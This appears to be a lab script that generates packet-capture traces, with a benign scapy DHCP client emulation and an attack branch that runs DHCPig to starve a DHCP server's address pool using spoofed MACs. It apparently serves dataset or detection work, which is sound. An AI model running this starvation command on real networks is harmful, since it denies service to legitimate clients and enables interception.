#!/bin/bash
# One branch per trace (MODE = trace name without .pcap); an unknown mode fails.
set -u
host="$1"; mode="$2"
sleep 4
VIP=$(getent hosts "$host" | awk '{print $1}')
echo "victim=$VIP mode=$mode"
case "$mode" in
  attack)   # T1557.003 DHCP starvation with DHCPig 2.7.3 (Kali): exhaust drains the pool with spoofed client MACs
    timeout 60 dhcpig exhaust eth0 --no-evict --no-journal --status-interval 0 -v 1; rc=$?; [ $rc -eq 0 ] || [ $rc -eq 124 ] || exit 1 ;;
  benign)   # three ordinary clients (distinct MACs) doing DISCOVER/OFFER/REQUEST/ACK 1.5 s apart, then one renewal (RFC 2131 client, scapy emulator)
    python3 - <<'EOF' || exit 1
import time
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, srp1, sendp, conf, mac2str
conf.checkIPaddr = False
for i, mac in enumerate(["02:42:0a:00:00:11", "02:42:0a:00:00:12", "02:42:0a:00:00:13"]):
    xid = 0x1000 + i
    base = Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")/IP(src="0.0.0.0", dst="255.255.255.255")/UDP(sport=68, dport=67)
    off = srp1(base/BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000)/DHCP(options=[("message-type","discover"),("hostname","ws-%d" % i),"end"]), iface="eth0", timeout=8, verbose=0)
    if off is None: raise SystemExit("no offer")
    ack = srp1(base/BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000)/DHCP(options=[("message-type","request"),("requested_addr",off[BOOTP].yiaddr),("server_id",off[IP].src),("hostname","ws-%d" % i),"end"]), iface="eth0", timeout=8, verbose=0)
    if ack is None: raise SystemExit("no ack")
    time.sleep(1.5)
EOF
    ;;
  *) echo "Error: mode '$mode' has no branch in gen.sh" >&2; exit 2;;
esac
